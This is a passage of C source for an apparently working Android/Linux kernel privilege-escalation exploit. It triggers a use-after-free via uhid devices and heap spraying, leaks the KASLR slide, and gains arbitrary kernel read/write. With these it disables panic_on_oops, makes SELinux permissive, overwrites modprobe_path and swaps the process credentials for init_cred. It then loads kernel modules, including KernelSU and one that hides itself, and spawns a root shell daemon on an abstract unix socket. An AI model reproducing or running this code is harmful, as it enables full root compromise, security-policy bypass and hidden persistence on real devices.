    put64(buf + C_OFF_FS, name);
    put32(buf + C_OFF_FS + 8, 0);   /* fs_flags: 0 -> "nodev" prefix */
    put64(buf + C_OFF_FS + 56, next);
}

/* read the fake entry's name bytes printed by show_filesystems() */
static int fs_read_raw(unsigned long long addr, unsigned char *out, int cap)
{
    unsigned char content[8192];
    int fd, n, i, tab = -1, start, end, chunk;

    build_fs_payload(g_payload, addr, 0);
    if (uhid_input_raw(g_host_fd, g_payload, sizeof(g_payload)) < 0)
        return -1;
    usleep(3000);
    fd = open("/proc/filesystems", O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, content, sizeof(content));
    close(fd);
    if (n <= 0)
        return -1;
    for (i = 0; i < n; i++)
        if (content[i] == '\t') { tab = i; break; }
    if (tab < 0)
        return -1;
    start = tab + 1;
    end = n;
    if (end > start && content[end - 1] == '\n')
        end--;
    chunk = end - start;
    if (chunk < 0)
        chunk = 0;
    if (chunk > cap)
        chunk = cap;
    memcpy(out, content + start, chunk);
    return chunk;
}

/* byte-wise read: %s stops at NUL, so splice NUL-separated chunks */
static int fs_read_bytes(unsigned long long addr, unsigned char *out, int n)
{
    int got = 0;
    unsigned long long cur = addr;

    while (got < n) {
        unsigned char tmp[8192];
        int k = fs_read_raw(cur, tmp, sizeof(tmp));
        int take;

        if (k < 0)
            return -1;
        take = k;
        if (take > n - got)
            take = n - got;
        memcpy(out + got, tmp, take);
        got += take;
        if (got >= n)
            break;
        /* the byte that terminated %s is 0x00 */
        out[got++] = 0;
        cur += (unsigned long long)k + 1;
    }
    return got;
}

static void hex8(const char *tag, unsigned long long a)
{
    unsigned char b[8];
    int n = fs_read_bytes(a, b, 8);
    mlog("%s n=%d %02x%02x%02x%02x%02x%02x%02x%02x\n", tag, n,
         b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]);
}

static unsigned long long rd64(unsigned long long a)
{
    unsigned char b[8];
    if (fs_read_bytes(a, b, 8) != 8)
        return 0;
    return (unsigned long long)b[0] | ((unsigned long long)b[1] << 8) |
           ((unsigned long long)b[2] << 16) | ((unsigned long long)b[3] << 24) |
           ((unsigned long long)b[4] << 32) | ((unsigned long long)b[5] << 40) |
           ((unsigned long long)b[6] << 48) | ((unsigned long long)b[7] << 56);
}

static unsigned int rd32(unsigned long long a)
{
    unsigned char b[4];
    if (fs_read_bytes(a, b, 4) != 4)
        return 0xffffffffu;
    return (unsigned int)b[0] | ((unsigned int)b[1] << 8) |
           ((unsigned int)b[2] << 16) | ((unsigned int)b[3] << 24);
}

static int g_uaf_pad = -1;
static int g_uaf_round;

/* One persistent pad device; each write creates a new touch sibling of it,
 * frees that touch input_dev on CPU0 and reclaims it with one fake dev.  The
 * first pad report consumes the pre-filled vals record, so every write needs a
 * fresh touch.  Keeping the pad alive avoids uhid teardown races between
 * rounds. */
static void uaf_trigger_once(void)
{
    unsigned char pat[SPRAY_LEN];
    unsigned char rep[2] = { 0x02, 0x02 };
    char node[192];
    int tfd = -1, evfd = -1;
    int rnd = g_uaf_round++;

    if (g_uaf_pad < 0) {
        int pfd = uhid_open();
        if (pfd < 0) { mlog("uaf: pad open fail"); return; }
        if (uhid_create(pfd, PAD_NAME, "uhidpair/99pad", 0x1102, rdesc_pad,
                        sizeof(rdesc_pad)) < 0) { close(pfd); return; }
        pump_until_start(pfd, now_ms() + 2000);
        mlog("uaf%d: pad up", rnd);
        usleep(200000);
        g_uaf_pad = pfd;
    }

    mlog("uaf%d: start", rnd);
    tfd = uhid_open();
    if (tfd < 0) { mlog("uaf: touch open fail"); return; }
    if (uhid_create(tfd, TOUCH_NAME, "uhidpair/99pad", 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0) { close(tfd); return; }
    pump_until_start(tfd, now_ms() + 2000);
    mlog("uaf%d: touch up", rnd);
    usleep(150000);
    if (find_event_by_phys_name("uhidpair/99pad", TOUCH_NAME, node,
                                sizeof(node)) < 0) {
        mlog("uaf: touch node fail");
        uhid_destroy(tfd);
        close(tfd);
        return;
    }
    mlog("uaf%d: node=%s", rnd, node);
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0) { uhid_destroy(tfd); close(tfd); return; }

    uhid_destroy(tfd);
    close(tfd);
    usleep(60000);
    close(evfd);

    mlog("uaf%d: touch gone, spray", rnd);
    build_fake_dev(pat, g_d + C_OFF_H, g_d + C_OFF_E);
    spray_kmalloc2k(pat);
    usleep(130000);
    mlog("uaf%d: report", rnd);
    uhid_input_raw(g_uaf_pad, rep, sizeof(rep));
    usleep(90000);
    mlog("uaf%d: done", rnd);
}

static void write_cred_field(unsigned long long target, unsigned long long value)
{
    unsigned char rep[2] = { 0x02, 0x02 };

    g_w_code = (unsigned short)(value & 0xffff);
    g_w_value = (unsigned int)((value >> 16) & 0xffffffff);
    build_anchor_payload(g_payload, g_d, g_slide, 4, target - 2);
    uhid_input_raw(g_host_fd, g_payload, sizeof(g_payload));
    usleep(20000);
    (void)rep;
    uaf_trigger_once();
}


/* ---- M3 root daemon: abstract unix socket "m3rootd" ---- */
static int m3_bind_abstract(int s, const char *name)
{
    struct sockaddr_un a; socklen_t len;
    memset(&a, 0, sizeof(a)); a.sun_family = AF_UNIX; a.sun_path[0] = 0;
    strncpy(a.sun_path + 1, name, sizeof(a.sun_path) - 2);
    len = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(name));
    return bind(s, (struct sockaddr *)&a, len);
}
static int m3_connect_abstract(int s, const char *name)
{
    struct sockaddr_un a; socklen_t len;
    memset(&a, 0, sizeof(a)); a.sun_family = AF_UNIX; a.sun_path[0] = 0;
    strncpy(a.sun_path + 1, name, sizeof(a.sun_path) - 2);
    len = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(name));
    return connect(s, (struct sockaddr *)&a, len);
}
static int m3_client(const char *cmd)
{
    int s = socket(AF_UNIX, SOCK_STREAM, 0); char buf[4096]; ssize_t n;
    if (s < 0 || m3_connect_abstract(s, "m3rootd") < 0) {
        fprintf(stderr, "M3SH connect fail errno=%d\n", errno); return 1;
    }
    { size_t len = strlen(cmd); (void)!write(s, cmd, len); (void)!write(s, "\n", 1); }
    shutdown(s, SHUT_WR);
    while ((n = read(s, buf, sizeof(buf))) > 0) (void)!write(1, buf, (size_t)n);
    close(s); return 0;
}
static void m3_rootd_spawn(void)
{
    pid_t d = fork();
    if (d < 0) { mlog("rootd fork failed errno=%d\n", errno); return; }
    if (d > 0) { mlog("M3_ROOTD pid=%d\n", (int)d); return; }
    setsid();
    { int s = socket(AF_UNIX, SOCK_STREAM, 0);
      if (s < 0 || m3_bind_abstract(s, "m3rootd") < 0) _exit(2);
      listen(s, 4);
      { int nul = open("/dev/null", O_RDWR);
        if (nul >= 0) { dup2(nul,0); dup2(nul,1); dup2(nul,2); } }
      for (;;) { int c = accept(s, NULL, NULL);
        if (c < 0) { usleep(10000); continue; }
        { pid_t p = fork();
          if (p == 0) { char cmd[768]; int n;
            dup2(c,0); dup2(c,1); dup2(c,2);
            n = (int)read(0, cmd, sizeof(cmd)-1);
            if (n > 0) { char *nl; cmd[n]=0; nl=strchr(cmd,'\n'); if (nl) *nl=0;
              execl("/system/bin/sh","sh","-c",cmd,(char*)0); }
            _exit(127); }
          close(c); if (p > 0) waitpid(p, NULL, 0); } } }
}
static int o3w_handoff_payload(void)
{
    const char *p = o3w_env("O3W_HANDOFF_PAYLOAD", "");
    pid_t c;
    int st = 0, rc;
    if (!p[0]) {
        mlog("O3W_HANDOFF missing payload path\n");
        return -1;
    }
    c = fork();
    if (c == 0) {
        setenv("O3P_AFTER_WACOM", "1", 1);
        setenv("O3P_O1_SHADOW", "1", 1);
        execl(p, "libo3p", "--after-wacom", (char *)0);
        _exit(127);
    }
    if (c < 0) {
        mlog("O3W_HANDOFF fork errno=%d\n", errno);
        return -1;
    }
    waitpid(c, &st, 0);
    rc = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
    mlog("O3W_HANDOFF rc=%d\n", rc);
    return rc;
}

static const char *const o3w_polcap_names[14] = {
    "network_peer_controls",
    "open_perms",
    "extended_socket_class",
    "always_check_network",
    "cgroup_seclabel",
    "nnp_nosuid_transition",
    "genfs_seclabel_symlinks",
    "ioctl_skip_cloexec",
    "userspace_initial_context",
    "netlink_xperm",
    "netif_wildcard",
    "genfs_seclabel_wildcard",
    "functionfs_seclabel",
    "memfd_class",
};

static void o3w_read_polcap(unsigned int *out_mask, unsigned int *out_valid)
{
    unsigned int mask = 0, valid = 0;
    size_t i;

    for (i = 0; i < sizeof(o3w_polcap_names) / sizeof(o3w_polcap_names[0]); i++) {
        char path[128];
        char b[8];
        int fd;

        snprintf(path, sizeof(path), "/sys/fs/selinux/policy_capabilities/%s",
                 o3w_polcap_names[i]);
        fd = open(path, O_RDONLY);
        if (fd >= 0) {
            ssize_t n = read(fd, b, 4);
            close(fd);
            if (n > 0 && (b[0] == '0' || b[0] == '1')) {
                valid |= (1u << i);
                if (b[0] == '1')
                    mask |= (1u << i);
            }
        }
    }
    *out_mask = mask;
    *out_valid = valid;
}

int main(int argc, char **argv)
{
    int is_m3sh = (argc > 2 && strcmp(argv[1], "m3sh") == 0);
    if (o3w_select_profile(!is_m3sh) != 0)
        return 3;
    if (is_m3sh)
        return m3_client(argv[2]);
    cpu_set_t set;
    unsigned long long invalid = 0x12345000ULL;
    unsigned long long d, base = 0, pbase = 0;
    unsigned long long slide = 0, worker = 0, target = 0;
    int mode = 2;
    unsigned low1 = 0, high = 0, low2 = 0;
    int touch_fd = -1, pad_fd = -1, host_fd = -1, host_evfd = -1;
    int evfd = -1;
    char node[32];
    int calibrated = 0;
    unsigned char payload[4096];
    unsigned char pat[SPRAY_LEN];

    {
        const char *m = argc > 1 ? argv[1] : "sel";

        if (!strcmp(m, "hop1"))
            mode = 0;
        else if (!strcmp(m, "mod"))
            mode = 1;
        else if (!strcmp(m, "leak"))
            mode = 3;
        else if (!strcmp(m, "path"))
            mode = 4;
        else if (!strncmp(m, "chunk", 5)) {
            mode = 5;
            g_off = atoi(m + 5);
        } else if (!strcmp(m, "root")) {
            mode = 7;
        }
        else if (!strcmp(m, "restore"))
            mode = 8;
        else if (!strcmp(m, "trig"))
            mode = 9; else if (!strcmp(m, "cap")) {
            mode = 6;
            g_off = argc > 2 ? atoi(argv[2]) : 0;
        }
        else
            mode = 2;
    }
    /* prepare fixcred module early, before any UAF trigger/reclaim work,
       so the kmalloc-2k spray layout stays the same as the earlier tests */
    {
        int f = open(o3w_env("O3W_FIXCRED", "/data/local/tmp/o3w/fixcred.ko"), O_RDONLY);
        if (f >= 0) {
            char mbuf[65536];
            ssize_t mn;
            g_fc_mfd = (int)syscall(SYS_memfd_create, "o3fc", 0);
            if (g_fc_mfd >= 0) {
                while ((mn = read(f, mbuf, sizeof(mbuf))) > 0) {
                    if (write(g_fc_mfd, mbuf, (size_t)mn) != mn) break;
                }
                lseek(g_fc_mfd, 0, SEEK_SET);
            }
            close(f);
        }
    }
    {
        int pf = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);

        if (pf >= 0) {
            (void)!write(pf, "0", 1);
            close(pf);
            mlog("panic_on_oops=0 set\n");
        } else {
            mlog("panic_on_oops write failed: %s\n", strerror(errno));
        }
    }

    CPU_ZERO(&set);
    CPU_SET(0, &set);
    sched_setaffinity(0, sizeof(set), &set);
    mlog("M1 chain start pid=%d invalid=%#llx\n", (int)getpid(), invalid);

    /* touch + pad pair */
    touch_fd = uhid_open();
    if (touch_fd < 0)
        return 1;
    if (uhid_create(touch_fd, TOUCH_NAME, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0)
        return 1;
    pump_until_start(touch_fd, now_ms() + 2000);
    usleep(300000);
    if (find_event_by_phys(PHYS_COMMON, node, sizeof(node)) < 0) {
        mlog("no touch evdev\n");
        return 1;
    }
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0)
        return 1;
    mlog("touch node=%s\n", node);

    pad_fd = uhid_open();
    if (pad_fd < 0)
        return 1;
    if (uhid_create(pad_fd, PAD_NAME, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        return 1;
    pump_until_start(pad_fd, now_ms() + 2000);
    usleep(300000);

    /* dual-report anchor: one uhid device leaks waitq low (report id 1)
     * and high (report id 2); base no longer depends on kmalloc reuse. */
    for (int attempt = 0; attempt < 8 && !calibrated; attempt++) {
        unsigned lo = 0, hi = 0;
        int fd = -1, efd = -1;
        char phys[40];

        snprintf(phys, sizeof(phys), "uhid-anchor/dual%d", attempt);
        usleep(150000);
        if (anchor_leak_dual(phys, &lo, &hi, &fd, &efd) < 0) {
            mlog("attempt %d: dual leak failed\n", attempt);
            continue;
        }
        base = (((unsigned long long)hi << 32) | lo) - UHID_WAITQ_SELF;
        calibrated = (base & 0x3fff) == 0;
        mlog("dual lo=%#x hi=%#x base=%#llx aligned=%s\n", lo, hi, base,
             calibrated ? "yes" : "NO");
        if (!calibrated) {
            close(efd);
            uhid_destroy(fd);
            close(fd);
            continue;
        }
        host_fd = fd;
        host_evfd = efd;
    }
    if (!calibrated) {
        mlog("calibration failed\n");
        return 1;
    }

    /* KASLR slide: worker.func low/high through throwaway anchors. */
    {
        int got = 0;

        for (int a = 0; a < 10 && !got; a++) {
            unsigned wl = 0, wh = 0;

            if (anchor_leak(rdesc_worker_lo, sizeof(rdesc_worker_lo),
                            "uhid-anchor/wlo", "uhid-anchor/wlo", &wl, NULL,
                            NULL) < 0)
                continue;
            if (anchor_leak(rdesc_worker_hi, sizeof(rdesc_worker_hi),
                            "uhid-anchor/whi", "uhid-anchor/whi", &wh, NULL,
                            NULL) < 0)
                continue;
            worker = ((unsigned long long)wh << 32) | wl;
            slide = worker - SYM_UIH_WORKER;
            mlog("worker=%#llx slide=%#llx\n", worker, slide);
            if ((slide & 0x1fffffULL) == 0 && (worker >> 48) == 0xffffULL)
                got = 1;
        }
        if (!got) {
            mlog("KASLR slide leak failed\n");
            return 1;
        }
    }

    if (mode == 7 || mode == 8 || mode == 9) {
        unsigned long long init_node, node, task = 0, inc;
        unsigned long long p;
        int found = 0;

        g_host_fd = host_fd;
        g_pad_fd = pad_fd;
        g_d = base + UHID_DATA_OFF;
        g_slide = slide;
        d = g_d;

        if (pad_fd >= 0) { uhid_destroy(pad_fd); close(pad_fd); pad_fd = -1; }
        if (touch_fd >= 0) { uhid_destroy(touch_fd); close(touch_fd); touch_fd = -1; }
        if (evfd >= 0) { close(evfd); evfd = -1; }
        if (spray_init() < 0) { mlog("socketpair failed\n"); return 1; }

        if (mode == 9) {
            for (int k = 0; k < 4; k++) {
                int fd2, n2;
                char vb[16] = "";
                write_cred_field(SYM_KPTR_RESTRICT + slide - 2, 0);
                usleep(60000);
                fd2 = open("/proc/sys/kernel/kptr_restrict", O_RDONLY);
                if (fd2 >= 0) {
                    n2 = read(fd2, vb, sizeof(vb) - 1);
                    if (n2 > 0) vb[n2] = 0;
                    close(fd2);
                }
                mlog("trig%d kptr_restrict=%s", k, vb);
            }
            return 0;
        }

        if (mode == 8) {
            unsigned long long fs = SYM_SYSFS_FS_TYPE + slide;

            g_w_code = (unsigned short)(fs & 0xffff);
            g_w_value = (unsigned int)((fs >> 16) & 0xffffffff);
            build_anchor_payload(g_payload, d, slide, 4,
                                 SYM_FILE_SYSTEMS + slide - 2);
            uhid_input_raw(host_fd, g_payload, sizeof(g_payload));
            usleep(20000);
            {
                unsigned char rep[2] = { 0x02, 0x02 };
                for (int i = 0; i < 4; i++) {
                    uhid_input_raw(pad_fd, rep, sizeof(rep));
                    usleep(25000);
                }
            }
            usleep(80000);
            {
                FILE *fsf = fopen("/proc/filesystems", "r");
                char lb[160] = "";
                if (fsf) { (void)!fgets(lb, sizeof(lb), fsf); fclose(fsf); }
                mlog("restore attempt first=%s\n", lb);
                return strstr(lb, "sysfs") ? 0 : 1;
            }
        }

        /* -1st trigger: panic_on_oops=0 so the transient-invalid real_cred
           window right after the cred write cannot reboot the device */
        write_cred_field(SYM_PANIC_ON_OOPS + slide, 0);
        usleep(60000);
        {
            int pf0 = open("/proc/sys/kernel/panic_on_oops", O_RDONLY);
            char pb0[8] = "";
            if (pf0 >= 0) { int n0 = read(pf0, pb0, 7); if (n0 > 0) pb0[n0] = 0; close(pf0); }
            mlog("pre panic_on_oops=%s", pb0);
        }

        /* 0th trigger: make SELinux permissive first, so the later UAF
           triggers do not hit SELinux hooks that read the transient real_cred */
        write_cred_field(SYM_SELINUX_STATE + slide + 1, 1);
        usleep(90000);
        {
            int ef0 = open("/sys/fs/selinux/enforce", O_RDONLY);
            char eb0[8] = "";
            if (ef0 >= 0) { int n0 = read(ef0, eb0, 7); if (n0 > 0) eb0[n0] = 0; close(ef0); }
            mlog("pre selinux enforce=%s", eb0);
        }

        /* 1st trigger: file_systems = fake file_system_type in anchor */
        p = d + C_OFF_FS;
        write_cred_field(SYM_FILE_SYSTEMS + slide, p);
        usleep(100000);
        mlog("file_systems=%#llx fs@%#llx\n", SYM_FILE_SYSTEMS + slide, p);

        /* walk task list and find ourselves */
        init_node = SYM_INIT_TASK + slide + TS_TASKS_OFF;
        node = rd64(init_node);
        mlog("init_task=%#llx first node=%#llx self pid=%d\n",
             SYM_INIT_TASK + slide, node, (int)getpid());
        for (int i = 0; i < 4096 && node && node != init_node; i++) {
            unsigned int pid;
            unsigned long long t = node - TS_TASKS_OFF;

            pid = rd32(t + TS_PID_OFF);
            if (pid == (unsigned int)getpid()) {
                task = t;
                found = 1;
                break;
            }
            node = rd64(node);
        }
        if (!found) {
            mlog("task not found\n");
            return 1;
        }
        {
            unsigned char comm[16];
            int cl = fs_read_bytes(task + TS_COMM_OFF, comm, 16);
            mlog("task=%#llx pid=%d comm=%.*s\n", task, (int)getpid(),
                 cl > 0 ? cl : 0, comm);
        }

        int mfd = g_fc_mfd;
        mlog("fixcred memfd=%d", mfd);

        /* one UAF write: install init_cred as task->cred.  This also overwrites
           real_cred's top two bytes with the EV_PWR type; fixcred.ko, loaded
           right after in this same task context, repairs both pointers. */
        inc = SYM_INIT_CRED + slide;
        write_cred_field(task + TS_CRED_OFF, inc);
        {
            char par[64];
            long fr;
            snprintf(par, sizeof(par), "cred=0x%llx", inc);
            fr = mfd >= 0 ? syscall(SYS_finit_module, mfd, par, 0) : -1;
            mlog("fixcred finit=%ld errno=%d", fr, (int)errno);
        }
        {
            unsigned long long cv = rd64(task + TS_CRED_OFF);
            unsigned long long rv = rd64(task + TS_REAL_CRED_OFF);
            mlog("verify cred=%#llx real=%#llx want=%#llx uid=%d euid=%d",
                 cv, rv, inc, (int)getuid(), (int)geteuid());
        }
        if (getuid() == 0) {
            int pf = open("/data/local/tmp/o3w/o3w_proof.txt",

                          O_WRONLY | O_CREAT | O_TRUNC, 0644);
            if (pf >= 0) {
                char b[128];
                int n = snprintf(b, sizeof(b), "uid=%d euid=%d cred=%#llx\n",
                                 (int)getuid(), (int)geteuid(), inc);
                (void)!write(pf, b, n);
                close(pf);
            }
            /* restore the hijacked global file_systems list head to the real
               first entry (sysfs_fs_type); retry because later UAF triggers
               in the same process are not always delivered */
            /* SELinux was made permissive before the file_systems trigger */
            {
                int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
                char eb[8] = "";
                if (ef >= 0) { int n = read(ef, eb, 7); if (n > 0) eb[n] = 0; close(ef); }
                mlog("selinux enforce=%s", eb);
            }
            {
                int fsok = 0;
                char par[256];
                unsigned int polcap_mask = 0, polcap_valid = 0;
                pid_t rc;

                o3w_read_polcap(&polcap_mask, &polcap_valid);
                if (polcap_valid != 0) {
                    snprintf(par, sizeof(par),
                             "fs_addr=0x%llx sysfs_addr=0x%llx sel_addr=0x%llx polcap_mask=0x%x polcap_valid=0x%x",
                             SYM_FILE_SYSTEMS + slide, SYM_SYSFS_FS_TYPE + slide,
                             SYM_SELINUX_STATE + slide, polcap_mask, polcap_valid);
                } else {
                    snprintf(par, sizeof(par), "fs_addr=0x%llx sysfs_addr=0x%llx",
                             SYM_FILE_SYSTEMS + slide, SYM_SYSFS_FS_TYPE + slide);
                }
                mlog("POLCAP_RESTORE valid=0x%x mask=0x%x sel=0x%llx\n",
                     polcap_valid, polcap_mask, SYM_SELINUX_STATE + slide);
                rc = fork();
                if (rc == 0) {
                    execl(o3w_env("O3W_RELINK", "/data/local/tmp/o3w/ksu_relink"),
                          "ksu_relink",
                          o3w_env("O3W_FSFIX", "/data/local/tmp/o3w/fsfix.ko"),
                          "/data/local/tmp/o3w/fsfix_re.ko",
                          par, (char *)0);
                    _exit(127);
                }
                if (rc > 0) {
                    int rcs = 0;
                    waitpid(rc, &rcs, 0);
                    mlog("fsfix child status=%d\n", rcs);
                }
                {
                    FILE *fsf = fopen("/proc/filesystems", "r");
                    char lb[160] = "";
                    if (fsf) { (void)!fgets(lb, sizeof(lb), fsf); fclose(fsf); }
                    mlog("fs after fsfix first=%s\n", lb);
                    fsok = strstr(lb, "sysfs") != NULL;
                }
                mlog("FS_RESTORE %s\n", fsok ? "OK" : "FAIL");
                hex8("fsvar after restore", SYM_FILE_SYSTEMS + slide);
                if (fsok) {
                    const char *comp = o3w_env("O3W_COMPANION", "");
                    if (comp[0]) {
                        const char *cpar = o3w_env("O3P_COMPANION_PARAM", "min_uid=10000");
                        int cst = 0;
                        pid_t cc = fork();
                        if (cc == 0) {
                            execl(o3w_env("O3W_RELINK", "/data/local/tmp/o3w/ksu_relink"),
                                  "ksu_relink", comp,
                                  "/data/local/tmp/o3w/companion_re.ko", cpar, (char *)0);
                            _exit(127);
                        }
                        if (cc > 0) waitpid(cc, &cst, 0);
                        usleep(250000);
                        {
                            FILE *md = fopen("/proc/modules", "r");
                            char ln[256];
                            /* hide_self=1 removes the module from /proc/modules,
                               so a successful finit_module is the authoritative
                               signal; keep the scan as a fallback. */
                            int clive = (cc > 0 && WIFEXITED(cst) &&
                                         WEXITSTATUS(cst) == 0) ? 1 : 0;
                            if (md) {
                                while (fgets(ln, sizeof(ln), md))
                                    if (!strncmp(ln, "o3selhide ", 10)) { clive = 1; break; }
                                fclose(md);
                            }
                            mlog("COMPANION_PARAM=%s\n", cpar);
                            mlog("COMPANION_MODULE_LIVE=%d\n", clive);
                        }
                    }
                    if (g_prof.is_o1) {
                        int hrc = o3w_handoff_payload();
                        mlog("ROOT ACHIEVED via cred overwrite\n");
                        return hrc < 0 ? 1 : hrc;
                    }
                    int kst = 0;
                    pid_t kc = fork();
                    if (kc == 0) {
                        execl(o3w_env("O3W_RELINK", "/data/local/tmp/o3w/ksu_relink"),
                              "ksu_relink",
                              o3w_env("O3W_KSU", "/data/local/tmp/o3w/ksu.ko"),
                              "/data/local/tmp/o3w/ksu_re.ko",
                              (char *)0);
                        _exit(127);
                    }
                    if (kc > 0) waitpid(kc, &kst, 0);
                    usleep(250000);
                    {
                        FILE *md = fopen("/proc/modules", "r");
                        char ln[256];
                        int live = 0;
                        if (md) {
                            while (fgets(ln, sizeof(ln), md))
                                if (!strncmp(ln, "kernelsu ", 9)) { live = 1; break; }
                            fclose(md);
                        }
                        mlog("KSU_MODULE_LIVE=%d\n", live);
                    }
                }
            }
            mlog("ROOT ACHIEVED via cred overwrite\n");
            if (o3w_env("O3W_ROOTD", "0")[0] == '1') m3_rootd_spawn();
            {
                pid_t c = fork();
                if (c == 0) {
                    int fd = open("/data/local/tmp/o3w/o3w_child.txt",
                                  O_WRONLY | O_CREAT | O_TRUNC, 0644);
                    if (fd >= 0) {
                        char b[96];
                        int n = snprintf(b, sizeof(b), "uid=%d euid=%d\n",
                                         (int)getuid(), (int)geteuid());
                        (void)!write(fd, b, n);
                        fsync(fd);
                        close(fd);
                    }
                    execl("/system/bin/sh", "sh", "-c",
                          "id > /data/local/tmp/o3w/o3w_exec.txt 2>&1; "
                          "echo RC=$? >> /data/local/tmp/o3w/o3w_exec.txt",
                          (char *)0);
                    _exit(127);
                } else if (c > 0) {
                    int st = 0;
                    waitpid(c, &st, 0);
                    mlog("fork child exited=%d code=%d\n", WIFEXITED(st),
                         WIFEXITED(st) ? WEXITSTATUS(st) : -1);
                } else {
                    mlog("fork failed errno=%d\n", errno);
                }
            }
        } else {
            mlog("cred write did not take effect\n");
        }
        return 0;
    }

    if (mode == 3) {
        mlog("leak-only done base=%#llx worker=%#llx slide=%#llx\n", base,
             worker, slide);
        return 0;
    }
    if (mode == 4) {
        unsigned long long M = SYM_MODPROBE_PATH + slide;
        static const struct { int off; unsigned short code; unsigned int value; } chunks[3] = {
            {12, 0x6d74, 0x00782f70}, /* "tm" + "p/x\\0"  -> path[12..17] */
            {6, 0x6f6c, 0x2f6c6163},  /* "lo" + "cal/"     -> path[6..11] */
            {0, 0x642f, 0x2f617461},  /* "/d" + "ata/"     -> path[0..5] */
        };
        unsigned char rep[2] = { 0x02, 0x02 };

        d = base + UHID_DATA_OFF;
        mlog("path mode: modprobe=%#llx d=%#llx\n", M, d);
        build_fake_dev(pat, d + C_OFF_H, d + C_OFF_E);
        if (spray_init() < 0) {
            mlog("socketpair failed\n");
            return 1;
        }
        mlog("destroy touch uhid\n");
        uhid_destroy(touch_fd);
        close(touch_fd);
        touch_fd = -1;
        usleep(100000);
        close(evfd);
        evfd = -1;
        mlog("spraying fake input_dev\n");
        spray_kmalloc2k(pat);
        usleep(150000);
        for (int i = 0; i < 3; i++) {
            g_w_code = chunks[i].code;
            g_w_value = chunks[i].value;
            build_anchor_payload(payload, d, slide, 4,
                                 M + (unsigned long long)chunks[i].off - 2);
            {
                int aw = uhid_input_raw(host_fd, payload, sizeof(payload));
                if (aw < 0) {
                    mlog("chunk %d anchor write failed: %s\n", i, strerror(errno));
                    return 1;
                }
            }
            usleep(20000);
            {
                int wr = uhid_input_raw(pad_fd, rep, sizeof(rep));
                usleep(40000);
                int wr2 = uhid_input_raw(pad_fd, rep, sizeof(rep));
                usleep(40000);
                mlog("chunk %d off=%d pad wr=%d/%d\n", i, chunks[i].off, wr, wr2);
            }
        }
        mlog("path write done\n");
        return 0;
    }

    if (mode == 6) {
        if (g_off < 0 || g_off > 4) { mlog("bad cap idx\n"); return 1; }
        target = g_prof.sym_cap_keys[g_off] + slide;
    } else if (mode == 5) {
        unsigned long long M = SYM_MODPROBE_PATH + slide;
        switch (g_off) {
        case 12: g_w_code = 0x6d74; g_w_value = 0x00782f70; break;
        case 6:  g_w_code = 0x6f6c; g_w_value = 0x2f6c6163; break;
        case 0:  g_w_code = 0x642f; g_w_value = 0x2f617461; break;
        default: mlog("bad chunk off %d\n", g_off); return 1;
        }
        target = M + (unsigned long long)g_off - 2;
    } else if (mode == 1)
        target = SYM_MODPROBE_PATH + slide - 2;
    else if (mode == 2)
        target = SYM_SELINUX_STATE + slide - 1;
    mlog("mode=%d target=%#llx\n", mode, target);

    d = base + UHID_DATA_OFF;
    pbase = d;

    /* write fake H/P/D into the host anchor input_buf */
    build_anchor_payload(payload, d, slide, mode, target);
    if (uhid_input_raw(host_fd, payload, sizeof(payload)) < 0) {
        mlog("anchor payload write failed: %s\n", strerror(errno));
        return 1;
    }
    mlog("payload written, H=%#llx\n", pbase + C_OFF_H);
    usleep(100000);

    /* reclaim the freed touch input_dev and point grab at H */
    build_fake_dev(pat, d + C_OFF_H, d + C_OFF_E);
    if (spray_init() < 0) {
        mlog("socketpair failed\n");
        return 1;
    }
    mlog("destroy touch uhid\n");
    uhid_destroy(touch_fd);
    close(touch_fd);
    touch_fd = -1;
    usleep(100000);
    close(evfd);
    evfd = -1;
    mlog("spraying fake input_dev\n");
    spray_kmalloc2k(pat);
    usleep(150000);

    mlog("pad report 0\n");
    {
        unsigned char rep[2] = { 0x02, 0x02 };

        uhid_input_raw(pad_fd, rep, sizeof(rep));
        usleep(30000);
        uhid_input_raw(pad_fd, rep, sizeof(rep));
        usleep(30000);
        uhid_input_raw(pad_fd, rep, sizeof(rep));
        usleep(30000);
        uhid_input_raw(pad_fd, rep, sizeof(rep));
    }
    mlog("M1 chain done (no crash)\n");
    {
        char b[80];
        int f = open("/sys/fs/selinux/enforce", O_RDONLY);
        if (f >= 0) {
            int n = read(f, b, sizeof(b) - 1);
            if (n > 0) { b[n] = 0; mlog("selinux enforce=%s", b); }
            close(f);
        } else {
            mlog("enforce read: %s\n", strerror(errno));
        }
        f = open("/proc/sys/kernel/modprobe", O_RDONLY);
        if (f >= 0) {
            int n = read(f, b, sizeof(b) - 1);
            if (n > 0) { b[n] = 0; mlog("modprobe=%s", b); }
            close(f);
        } else {
            mlog("modprobe read: %s\n", strerror(errno));
        }
    }
    return 0;
}
